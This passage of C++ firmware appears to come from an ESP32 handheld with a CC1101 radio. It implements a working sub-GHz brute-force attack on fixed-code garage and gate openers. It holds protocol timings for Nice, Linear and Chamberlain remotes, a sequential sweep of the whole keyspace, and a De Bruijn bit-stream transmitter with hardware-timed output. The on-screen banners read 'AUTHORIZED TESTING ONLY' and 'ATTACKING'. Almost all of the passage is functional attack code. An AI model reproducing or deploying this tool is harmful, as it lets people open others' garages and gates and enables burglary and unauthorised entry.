    {"Nice 12-bit",   433920000, 12, 700, 1400, 700, 25200, 100, 3},
    {"Linear 10-bit", 300000000, 10, 500, 1000, 500, 18000, 100, 3},
    {"Chamberlain 9", 300000000,  9, 500, 1500, 500, 39000, 100, 3}
};

int currentProtocol = PROTO_CAME_12;
bool bruteRunning = false;
bool brutePaused = false;
uint32_t currentCode = 0;
uint32_t maxCode = 0;
uint32_t startCode = 0;
uint32_t endCode = 0;
unsigned long startTime = 0;
unsigned long lastDisplayUpdate = 0;
unsigned long lastButtonCheck = 0;

bool useDeBruijn = true;
uint32_t deBruijnBit = 0;
uint32_t deBruijnLength = 0;

uint8_t* deBruijnA = nullptr;
int deBruijnN = 0;
int deBruijnT = 0;
int deBruijnP = 0;
int deBruijnOutputIdx = 0;
bool deBruijnHasMore = true;

RCSwitch bruteSwitch = RCSwitch();

// ============================================================
// RMT HARDWARE-TIMED TRANSMISSION (ESP32-S3 safe: uses CC1101_GDO0_PIN)
// ============================================================
#define RMT_TX_CHANNEL    RMT_CHANNEL_0
#define RMT_CLK_DIV       80              // 80MHz / 80 = 1MHz = 1us per tick
#define RMT_MAX_SYMBOLS   256
#define RMT_BATCH_SIZE    64

static rmt_item32_t rmtSymbols[RMT_MAX_SYMBOLS];
bool rmtInitialized = false;

bool initRMT() {
    if (rmtInitialized) {
        return true;
    }

    Serial.printf("[RMT-INIT] GDO0 TX pin = GPIO%d, Channel = %d\n", CC1101_GDO0_PIN, RMT_TX_CHANNEL);
    Serial.flush();

    rmt_config_t config;
    memset(&config, 0, sizeof(config));

    config.rmt_mode = RMT_MODE_TX;
    config.channel = RMT_TX_CHANNEL;
    config.gpio_num = (gpio_num_t)CC1101_GDO0_PIN;
    config.clk_div = RMT_CLK_DIV;
    config.mem_block_num = 2;  // ESP32-S3 has 4 TX blocks total (48 symbols/block); 2 blocks = safe headroom

    config.tx_config.loop_en = false;
    config.tx_config.carrier_en = false;
    config.tx_config.idle_output_en = true;
    config.tx_config.idle_level = RMT_IDLE_LEVEL_LOW;
    config.tx_config.carrier_duty_percent = 50;
    config.tx_config.carrier_freq_hz = 0;
    config.tx_config.carrier_level = RMT_CARRIER_LEVEL_LOW;

    esp_err_t err = rmt_config(&config);
    if (err != ESP_OK) {
        Serial.printf("[RMT-INIT] rmt_config FAILED: %d\n", err);
        return false;
    }

    err = rmt_driver_install(RMT_TX_CHANNEL, 0, 0);
    if (err != ESP_OK) {
        Serial.printf("[RMT-INIT] rmt_driver_install FAILED: %d\n", err);
        return false;
    }

    rmtInitialized = true;
    Serial.println("[RMT-INIT] SUCCESS - Hardware TX ready, 1us resolution");
    return true;
}

void deinitRMT() {
    if (rmtInitialized) {
        rmt_driver_uninstall(RMT_TX_CHANNEL);
        rmtInitialized = false;
        Serial.println("[RMT] Driver uninstalled");
    }
}

static uint32_t rmtTxCount = 0;
void rmtTransmit(rmt_item32_t* items, size_t numItems) {
    if (!rmtInitialized) {
        Serial.println("[RMT-TX] ERROR: Not initialized!");
        return;
    }

    rmtTxCount++;
    if (rmtTxCount <= 3) {
        Serial.printf("[RMT-TX] #%lu: %u symbols...\n", (unsigned long)rmtTxCount, (unsigned int)numItems);
    }

    esp_err_t err = rmt_write_items(RMT_TX_CHANNEL, items, numItems, true);

    if (rmtTxCount <= 3) {
        Serial.printf("[RMT-TX] #%lu: rmt_write_items returned %d\n", (unsigned long)rmtTxCount, err);
    }
}

inline void encodeBitToRMT(rmt_item32_t* item, bool bit, const ProtocolDef& proto) {
    if (bit) {
        item->level0 = 1;
        item->duration0 = proto.longPulse;
        item->level1 = 0;
        item->duration1 = proto.shortPulse;
    } else {
        item->level0 = 1;
        item->duration0 = proto.shortPulse;
        item->level1 = 0;
        item->duration1 = proto.longPulse;
    }
}

inline void encodePilotToRMT(rmt_item32_t* item, const ProtocolDef& proto) {
    item->level0 = 1;
    item->duration0 = proto.pilotHigh;
    item->level1 = 0;
    item->duration1 = (proto.pilotLow > 32767) ? 32767 : proto.pilotLow;
}

void safeDelayMicroseconds(uint32_t us) {
    while (us > 16000) {
        delayMicroseconds(16000);
        us -= 16000;
    }
    if (us > 0) {
        delayMicroseconds(us);
    }
}

void initDeBruijn(int n) {
    if (deBruijnA) {
        delete[] deBruijnA;
        deBruijnA = nullptr;
    }
    deBruijnN = n;
    deBruijnA = new (std::nothrow) uint8_t[n + 1]();

    if (deBruijnA == nullptr) {
        Serial.println("[ERROR] De Bruijn allocation failed!");
        deBruijnHasMore = false;
        return;
    }

    deBruijnT = 1;
    deBruijnP = 1;
    deBruijnOutputIdx = 1;
    deBruijnHasMore = true;
    deBruijnLength = (1UL << n);
    deBruijnBit = 0;
}

void cleanupDeBruijn() {
    if (deBruijnA) {
        delete[] deBruijnA;
        deBruijnA = nullptr;
    }
    deBruijnHasMore = false;
}

int nextDeBruijnBit() {
    while (deBruijnHasMore) {
        if (deBruijnT > deBruijnN) {
            if (deBruijnN % deBruijnP == 0) {
                if (deBruijnOutputIdx <= deBruijnP) {
                    return deBruijnA[deBruijnOutputIdx++];
                }
                deBruijnOutputIdx = 1;
            }
            do {
                deBruijnT--;
                if (deBruijnT == 0) {
                    deBruijnHasMore = false;
                    return -1;
                }
            } while (deBruijnA[deBruijnT] == 1);

            deBruijnA[deBruijnT]++;
            deBruijnP = deBruijnT;
            deBruijnT++;
        } else {
            deBruijnA[deBruijnT] = deBruijnA[deBruijnT - deBruijnP];
            deBruijnT++;
        }
    }
    return -1;
}

void transmitBit(bool bit, const ProtocolDef& proto) {
    if (bit) {
        digitalWrite(CC1101_GDO0_PIN, HIGH);
        delayMicroseconds(proto.longPulse);
        digitalWrite(CC1101_GDO0_PIN, LOW);
        delayMicroseconds(proto.shortPulse);
    } else {
        digitalWrite(CC1101_GDO0_PIN, HIGH);
        delayMicroseconds(proto.shortPulse);
        digitalWrite(CC1101_GDO0_PIN, LOW);
        delayMicroseconds(proto.longPulse);
    }
}

void transmitPilot(const ProtocolDef& proto) {
    digitalWrite(CC1101_GDO0_PIN, HIGH);
    safeDelayMicroseconds(proto.pilotHigh);
    digitalWrite(CC1101_GDO0_PIN, LOW);
    safeDelayMicroseconds(proto.pilotLow);
}

const int rcSwitchProtocolMap[PROTO_COUNT] = { 1, 2, 5, 1 };

void transmitCode(uint32_t code, const ProtocolDef& proto) {
    int rcProto = rcSwitchProtocolMap[currentProtocol];
    bruteSwitch.setProtocol(rcProto);
    bruteSwitch.setPulseLength(proto.shortPulse);

    for (int rep = 0; rep < proto.repetitions; rep++) {
        bruteSwitch.send(code, proto.bitLength);
        safeDelayMicroseconds(proto.interCodeDelay);
        yield();
    }
}

void transmitDeBruijnStream(const ProtocolDef& proto) {
    Serial.printf("[RMT-BRUTE] DeBruijn start: %s, %.2f MHz, %d bits\n",
                  proto.name, proto.frequency / 1000000.0, proto.bitLength);

    if (!rmtInitialized && !initRMT()) {
        Serial.println("[RMT-BRUTE] RMT init FAILED - aborting");
        return;
    }

    int waitCount = 0;
    while (pcf.digitalRead(SUB_BTN_UP) == LOW) {
        yield();
        delay(10);
        if (++waitCount > 500) {
            Serial.println("[RMT-BRUTE] Timeout waiting for button release");
            return;
        }
    }
    delay(100);

    ELECHOUSE_cc1101.setModulation(2);
    ELECHOUSE_cc1101.setMHZ(proto.frequency / 1000000.0);
    ELECHOUSE_cc1101.setPA(12);
    ELECHOUSE_cc1101.SetTx();

    int pilotSymbols = 1;
    rmtSymbols[0].level0 = 1;
    rmtSymbols[0].duration0 = proto.pilotHigh;
    rmtSymbols[0].level1 = 0;
    if (proto.pilotLow > 32767) {
        rmtSymbols[0].duration1 = 32767;
        rmtSymbols[1].level0 = 0;
        rmtSymbols[1].duration0 = proto.pilotLow - 32767;
        rmtSymbols[1].level1 = 0;
        rmtSymbols[1].duration1 = 0;
        pilotSymbols = 2;
    } else {
        rmtSymbols[0].duration1 = proto.pilotLow;
    }
    rmtTransmit(rmtSymbols, pilotSymbols);

    initDeBruijn(proto.bitLength);
    if (!deBruijnHasMore) {
        ELECHOUSE_cc1101.setSidle();
        return;
    }
    Serial.printf("[RMT-BRUTE] De Bruijn ready, total bits: %lu\n", (unsigned long)deBruijnLength);

    uint32_t bitsSent = 0;
    int symbolIdx = 0;
    uint32_t batchCount = 0;

    int bit;
    while ((bit = nextDeBruijnBit()) >= 0 && bruteRunning) {
        encodeBitToRMT(&rmtSymbols[symbolIdx], bit == 1, proto);
        symbolIdx++;
        bitsSent++;
        deBruijnBit = bitsSent;

        if (symbolIdx >= RMT_BATCH_SIZE) {
            batchCount++;
            rmtTransmit(rmtSymbols, symbolIdx);
            symbolIdx = 0;
            yield();

            if (pcf.digitalRead(SUB_BTN_UP) == LOW) {
                bruteRunning = false;
                break;
            }

            if (pcf.digitalRead(SUB_BTN_DOWN) == LOW) {
                brutePaused = true;
                delay(200);
                while (brutePaused && bruteRunning) {
                    yield();
                    updateBruteDisplay();
                    if (pcf.digitalRead(SUB_BTN_DOWN) == LOW) {
                        brutePaused = false;
                        delay(200);
                    }
                    if (pcf.digitalRead(SUB_BTN_UP) == LOW) {
                        bruteRunning = false;
                        brutePaused = false;
                    }
                    delay(50);
                }
            }

            if ((bitsSent & 0xFF) == 0) {
                updateBruteDisplay();
            }

            if (batchCount % 100 == 0) {
                Serial.printf("[RMT-BRUTE] Progress: %lu bits sent, %lu batches\n",
                              (unsigned long)bitsSent, (unsigned long)batchCount);
            }
        }
    }

    if (symbolIdx > 0 && bruteRunning) {
        rmtTransmit(rmtSymbols, symbolIdx);
        symbolIdx = 0;
    }

    if (bruteRunning) {
        int trailingBits = proto.bitLength - 1;
        symbolIdx = 0;
        for (int i = 0; i < trailingBits; i++) {
            encodeBitToRMT(&rmtSymbols[symbolIdx++], false, proto);
            if (symbolIdx >= RMT_BATCH_SIZE) {
                rmtTransmit(rmtSymbols, symbolIdx);
                symbolIdx = 0;
                yield();
            }
        }
        if (symbolIdx > 0) {
            rmtTransmit(rmtSymbols, symbolIdx);
        }
    }

    ELECHOUSE_cc1101.setSidle();
    cleanupDeBruijn();

    Serial.printf("[RMT-BRUTE] Attack finished. Bits sent: %lu, Running: %d\n",
                  (unsigned long)deBruijnBit, bruteRunning);
}

void runSequentialBrute(const ProtocolDef& proto) {
    if (!rmtInitialized && !initRMT()) {
        Serial.println("[RMT-SEQ] RMT init FAILED!");
        return;
    }

    int waitCount = 0;
    while (pcf.digitalRead(SUB_BTN_UP) == LOW) {
        yield();
        delay(10);
        if (++waitCount > 500) {
            return;
        }
    }
    delay(100);

    ELECHOUSE_cc1101.setModulation(2);
    ELECHOUSE_cc1101.setMHZ(proto.frequency / 1000000.0);
    ELECHOUSE_cc1101.setPA(12);
    ELECHOUSE_cc1101.SetTx();

    Serial.printf("[RMT-SEQ] Starting loop: codes %lu to %lu\n",
                  (unsigned long)startCode, (unsigned long)endCode);

    uint32_t codesTransmitted = 0;

    for (uint32_t code = startCode; code <= endCode && bruteRunning; code++) {
        currentCode = code;
        int symbolIdx = 0;

        rmtSymbols[symbolIdx].level0 = 1;
        rmtSymbols[symbolIdx].duration0 = proto.pilotHigh;
        rmtSymbols[symbolIdx].level1 = 0;
        if (proto.pilotLow > 32767) {
            rmtSymbols[symbolIdx].duration1 = 32767;
            symbolIdx++;
            rmtSymbols[symbolIdx].level0 = 0;
            rmtSymbols[symbolIdx].duration0 = proto.pilotLow - 32767;
            rmtSymbols[symbolIdx].level1 = 0;
            rmtSymbols[symbolIdx].duration1 = 0;
        } else {
            rmtSymbols[symbolIdx].duration1 = proto.pilotLow;
        }
        symbolIdx++;

        for (int i = proto.bitLength - 1; i >= 0; i--) {
            bool bit = (code >> i) & 1;
            encodeBitToRMT(&rmtSymbols[symbolIdx], bit, proto);
            symbolIdx++;
        }

        for (int rep = 0; rep < proto.repetitions && bruteRunning; rep++) {
            rmtTransmit(rmtSymbols, symbolIdx);
            if (proto.interCodeDelay > 0) {
                if (proto.interCodeDelay > 32000) {
                    delay(proto.interCodeDelay / 1000);
                } else {
                    delayMicroseconds(proto.interCodeDelay);
                }
            }
            yield();
        }

        codesTransmitted++;

        if (codesTransmitted <= 3) {
            Serial.printf("[RMT-SEQ] Code 0x%03lX transmitted (%d symbols)\n",
                          (unsigned long)code, symbolIdx);
        }

        if ((code & 0x0F) == 0) {
            yield();
            if (pcf.digitalRead(SUB_BTN_UP) == LOW) {
                bruteRunning = false;
                break;
            }
            if (pcf.digitalRead(SUB_BTN_DOWN) == LOW) {
                brutePaused = !brutePaused;
                delay(300);
            }
        }

        if ((code % 100) == 0 || code == endCode) {
            updateBruteDisplay();
        }

        while (brutePaused && bruteRunning) {
            yield();
            if (pcf.digitalRead(SUB_BTN_DOWN) == LOW) {
                brutePaused = false;
                delay(300);
            }
            if (pcf.digitalRead(SUB_BTN_UP) == LOW) {
                bruteRunning = false;
            }
            updateBruteDisplay();
            delay(50);
        }

        if (codesTransmitted % 500 == 0) {
            Serial.printf("[RMT-SEQ] Progress: %lu codes sent\n", (unsigned long)codesTransmitted);
        }
    }

    ELECHOUSE_cc1101.setSidle();
    Serial.printf("[RMT-SEQ] Finished. Codes transmitted: %lu\n", (unsigned long)codesTransmitted);
}

void updateBruteDisplay() {
    if (millis() - lastDisplayUpdate < 300) return;
    lastDisplayUpdate = millis();

    yield();

    const ProtocolDef& proto = protocols[currentProtocol];

    tft.fillRect(0, 115, 240, 115, TFT_BLACK);

    tft.setTextSize(1);
    tft.setTextColor(TFT_CYAN, TFT_BLACK);
    tft.setCursor(10, 85);
    tft.print("Protocol: ");
    tft.setTextColor(TFT_WHITE, TFT_BLACK);
    tft.print(proto.name);

    tft.setTextColor(TFT_CYAN, TFT_BLACK);
    tft.setCursor(10, 100);
    tft.print("Freq: ");
    tft.setTextColor(TFT_WHITE, TFT_BLACK);
    tft.printf("%.2f MHz", proto.frequency / 1000000.0);

    tft.setTextColor(TFT_CYAN, TFT_BLACK);
    tft.setCursor(130, 100);
    tft.print("Mode: ");
    tft.setTextColor(TFT_YELLOW, TFT_BLACK);
    tft.print(useDeBruijn ? "DeBruijn" : "Sequential");

    float progress = 0;
    if (useDeBruijn && bruteRunning) {
        uint32_t totalBits = deBruijnLength + proto.bitLength - 1;
        progress = (totalBits > 0) ? (deBruijnBit * 100.0f / totalBits) : 0;
    } else {
        uint32_t total = endCode - startCode + 1;
        uint32_t done = currentCode - startCode;
        progress = (total > 0) ? (done * 100.0f / total) : 0;
    }

    tft.setTextColor(TFT_CYAN, TFT_BLACK);
    tft.setCursor(10, 120);
    tft.print("Progress: ");
    tft.setTextColor(TFT_WHITE, TFT_BLACK);
    tft.printf("%.1f%%", progress);

    tft.setTextColor(TFT_CYAN, TFT_BLACK);
    tft.setCursor(10, 135);
    if (useDeBruijn && bruteRunning) {
        tft.print("Bits: ");
        tft.setTextColor(TFT_WHITE, TFT_BLACK);
        tft.printf("%lu / %lu", (unsigned long)deBruijnBit, (unsigned long)deBruijnLength);
    } else {
        tft.print("Code: ");
        tft.setTextColor(TFT_WHITE, TFT_BLACK);
        tft.printf("%lu / %lu", (unsigned long)currentCode, (unsigned long)endCode);
    }

    int barWidth = 200;
    int barHeight = 20;
    int barX = 20;
    int barY = 155;
    int fillWidth = (progress * barWidth) / 100;

    tft.drawRect(barX - 1, barY - 1, barWidth + 2, barHeight + 2, TFT_WHITE);
    tft.fillRect(barX, barY, barWidth, barHeight, TFT_DARKGREY);

    uint16_t barColor = (progress < 33) ? ORANGE : TFT_YELLOW;
    if (fillWidth > 0) {
        tft.fillRect(barX, barY, fillWidth, barHeight, barColor);
    }

    unsigned long elapsed = (millis() - startTime) / 1000;
    tft.setTextColor(TFT_CYAN, TFT_BLACK);
    tft.setCursor(10, 185);
    tft.print("Time: ");
    tft.setTextColor(TFT_WHITE, TFT_BLACK);
    tft.printf("%lu:%02lu", elapsed / 60, elapsed % 60);

    if (progress > 0 && progress < 100) {
        unsigned long eta = (elapsed * (100 - progress)) / progress;
        tft.setCursor(100, 185);
        tft.setTextColor(TFT_CYAN, TFT_BLACK);
        tft.print("ETA: ");
        tft.setTextColor(TFT_WHITE, TFT_BLACK);
        tft.printf("%lu:%02lu", eta / 60, eta % 60);
    }

    tft.setCursor(10, 205);
    if (bruteRunning) {
        if (brutePaused) {
            tft.setTextColor(TFT_YELLOW, TFT_BLACK);
            tft.print("PAUSED - DOWN to resume, UP to stop");
        } else {
            tft.setTextColor(ORANGE, TFT_BLACK);
            tft.print("ATTACKING - UP=Stop DOWN=Pause");
        }
    } else {
        tft.setTextColor(TFT_YELLOW, TFT_BLACK);
        tft.print("READY - UP=Start");
    }
}

void drawHeader() {
    tft.fillRect(0, 0, 240, 75, TFT_BLACK);

    tft.setTextColor(ORANGE, TFT_BLACK);
    tft.setTextSize(1);
    tft.setCursor(50, 5);
    tft.print("SUB-GHz BRUTE FORCE");

    tft.setTextColor(ORANGE, TFT_BLACK);
    tft.setCursor(30, 20);
    tft.print("AUTHORIZED TESTING ONLY");

    tft.drawLine(0, 35, 240, 35, ORANGE);

    tft.setTextColor(TFT_WHITE, TFT_BLACK);
    tft.setCursor(10, 42);
    tft.print("< ");
    tft.setTextColor(TFT_CYAN, TFT_BLACK);
    tft.print(protocols[currentProtocol].name);
    tft.setTextColor(TFT_WHITE, TFT_BLACK);
    tft.print(" >");

    uint32_t keyspace = 1UL << protocols[currentProtocol].bitLength;
    tft.setTextColor(TFT_YELLOW, TFT_BLACK);
    tft.setCursor(10, 57);
    tft.printf("Keyspace: %lu codes", (unsigned long)keyspace);

    float timePerCode = 0.1f;
    float totalTime = keyspace * timePerCode;
    tft.setCursor(140, 57);
    tft.printf("~%.0fs", totalTime);

    tft.drawLine(0, 72, 240, 72, ORANGE);
}

void runUI() {
    static constexpr int STATUS_BAR_Y_OFFSET = 20;
    static constexpr int STATUS_BAR_HEIGHT = 16;
    static constexpr int ICON_SIZE = 16;
    static constexpr int ICON_NUM = 5;

    static int iconX[ICON_NUM] = {50, 90, 130, 170, 10};
    static int iconY = STATUS_BAR_Y_OFFSET;

    static const unsigned char* icons[ICON_NUM] = {
        bitmap_icon_power,
        bitmap_icon_sort_down_minus,
        bitmap_icon_sort_up_plus,
        bitmap_icon_random,
        bitmap_icon_go_back
    };

    if (!uiDrawn) {
        tft.drawLine(0, 19, 240, 19, TFT_WHITE);
        tft.fillRect(0, STATUS_BAR_Y_OFFSET, SUB_SCREEN_WIDTH, STATUS_BAR_HEIGHT, DARK_GRAY);

        for (int i = 0; i < ICON_NUM; i++) {
            if (icons[i] != NULL) {
                tft.drawBitmap(iconX[i], iconY, icons[i], ICON_SIZE, ICON_SIZE, TFT_WHITE);
            }
        }
        tft.drawLine(0, STATUS_BAR_Y_OFFSET + STATUS_BAR_HEIGHT, SUB_SCREEN_WIDTH,
                     STATUS_BAR_Y_OFFSET + STATUS_BAR_HEIGHT, ORANGE);
        uiDrawn = true;
    }

    static unsigned long lastAnimationTime = 0;
    static int animationState = 0;
    static int activeIcon = -1;

    if (animationState > 0 && millis() - lastAnimationTime >= 150) {
        if (animationState == 1) {
            tft.drawBitmap(iconX[activeIcon], iconY, icons[activeIcon],
                          ICON_SIZE, ICON_SIZE, TFT_WHITE);
            animationState = 2;

            switch (activeIcon) {
                case 0:
                    if (!bruteRunning) {
                        startCode = 0;
                        endCode = (1UL << protocols[currentProtocol].bitLength) - 1;
                        currentCode = startCode;
                        maxCode = endCode;
                        startTime = millis();
                        bruteRunning = true;
                        brutePaused = false;

                        ELECHOUSE_cc1101.setMHZ(protocols[currentProtocol].frequency / 1000000.0);

                        if (useDeBruijn) {
                            transmitDeBruijnStream(protocols[currentProtocol]);
                        } else {
                            runSequentialBrute(protocols[currentProtocol]);
                        }
                        bruteRunning = false;
                    } else {
                        bruteRunning = false;
                    }
                    drawHeader();
                    updateBruteDisplay();
                    break;

                case 1:
                    if (!bruteRunning) {
                        currentProtocol = (currentProtocol - 1 + PROTO_COUNT) % PROTO_COUNT;
                        ELECHOUSE_cc1101.setMHZ(protocols[currentProtocol].frequency / 1000000.0);
                        drawHeader();
                        updateBruteDisplay();
                    }
                    break;

                case 2:
                    if (!bruteRunning) {
                        currentProtocol = (currentProtocol + 1) % PROTO_COUNT;
                        ELECHOUSE_cc1101.setMHZ(protocols[currentProtocol].frequency / 1000000.0);
                        drawHeader();
                        updateBruteDisplay();
                    }
                    break;

                case 3:
                    if (!bruteRunning) {
                        useDeBruijn = !useDeBruijn;
                        drawHeader();
                        updateBruteDisplay();
                    }
                    break;

                case 4:
                    bruteRunning = false;
                    feature_exit_requested = true;
                    cleanupSubGHz();
                    setupTouchscreen();
                    break;
            }
        } else if (animationState == 2) {
            animationState = 0;
            activeIcon = -1;
        }
        lastAnimationTime = millis();
    }

    static unsigned long lastTouchCheck = 0;
    const unsigned long touchCheckInterval = 50;

    if (millis() - lastTouchCheck >= touchCheckInterval) {
        if (ts.touched() && feature_active) {
            TS_Point p = ts.getPoint();
            int x = ::map(p.x, TS_MINX, TS_MAXX, 0, SUB_SCREEN_WIDTH - 1);
            int y = ::map(p.y, TS_MAXY, TS_MINY, 0, SUB_SCREEN_HEIGHT - 1);

            if (y > STATUS_BAR_Y_OFFSET && y < STATUS_BAR_Y_OFFSET + STATUS_BAR_HEIGHT) {
                for (int i = 0; i < ICON_NUM; i++) {
                    if (x > iconX[i] && x < iconX[i] + ICON_SIZE) {
                        if (icons[i] != NULL && animationState == 0) {
                            tft.drawBitmap(iconX[i], iconY, icons[i],
                                          ICON_SIZE, ICON_SIZE, TFT_BLACK);
                            animationState = 1;
                            activeIcon = i;
                            lastAnimationTime = millis();
                        }
                        break;
                    }
                }
            }
        }
        lastTouchCheck = millis();
    }
}

void subBruteSetup() {
    prepareRadioBusForCC1101();
    cleanupDeBruijn();

    ELECHOUSE_cc1101.setGDO0(CC1101_GDO0_PIN);
    ELECHOUSE_cc1101.Init();
    ELECHOUSE_cc1101.setModulation(2);  // ASK/OOK
    ELECHOUSE_cc1101.setMHZ(protocols[currentProtocol].frequency / 1000000.0);
    ELECHOUSE_cc1101.setPA(12);

    if (!initRMT()) {
        Serial.println("[ERROR] RMT init failed - falling back to software timing");
        bruteSwitch.enableTransmit(CC1101_GDO0_PIN);
    }

    pcf.pinMode(SUB_BTN_LEFT, INPUT_PULLUP);
    pcf.pinMode(SUB_BTN_RIGHT, INPUT_PULLUP);
    pcf.pinMode(SUB_BTN_DOWN, INPUT_PULLUP);
    pcf.pinMode(SUB_BTN_UP, INPUT_PULLUP);

    tft.setRotation(2);
    tft.fillScreen(TFT_BLACK);

    setupTouchscreen();

    float currentBatteryVoltage = readBatteryVoltage();
    drawStatusBar(currentBatteryVoltage, false);

    drawHeader();
    updateBruteDisplay();
    uiDrawn = false;

    bruteRunning = false;
    brutePaused = false;
    currentCode = 0;
}

void subBruteLoop() {
    runUI();

    static unsigned long lastDebounceTime = 0;
    const unsigned long debounceDelay = 200;

    if (!bruteRunning) {
        if (pcf.digitalRead(SUB_BTN_LEFT) == LOW && millis() - lastDebounceTime > debounceDelay) {
            currentProtocol = (currentProtocol - 1 + PROTO_COUNT) % PROTO_COUNT;
            ELECHOUSE_cc1101.setMHZ(protocols[currentProtocol].frequency / 1000000.0);
            drawHeader();
            updateBruteDisplay();
            lastDebounceTime = millis();
        }

        if (pcf.digitalRead(SUB_BTN_RIGHT) == LOW && millis() - lastDebounceTime > debounceDelay) {
            currentProtocol = (currentProtocol + 1) % PROTO_COUNT;
            ELECHOUSE_cc1101.setMHZ(protocols[currentProtocol].frequency / 1000000.0);
            drawHeader();
            updateBruteDisplay();
            lastDebounceTime = millis();
        }

        if (pcf.digitalRead(SUB_BTN_UP) == LOW && millis() - lastDebounceTime > debounceDelay) {
            startCode = 0;
            endCode = (1UL << protocols[currentProtocol].bitLength) - 1;
            currentCode = startCode;
            maxCode = endCode;
            startTime = millis();
            bruteRunning = true;
            brutePaused = false;

            drawHeader();

            if (useDeBruijn) {
                transmitDeBruijnStream(protocols[currentProtocol]);
            } else {
                runSequentialBrute(protocols[currentProtocol]);
            }

            bruteRunning = false;
            updateBruteDisplay();
            lastDebounceTime = millis();
        }

        if (pcf.digitalRead(SUB_BTN_DOWN) == LOW && millis() - lastDebounceTime > debounceDelay) {
            useDeBruijn = !useDeBruijn;
            drawHeader();
            updateBruteDisplay();
            lastDebounceTime = millis();
        }
    }

    if (bruteRunning && millis() - lastDisplayUpdate > 500) {
        updateBruteDisplay();
    }
}

}  // namespace subbrute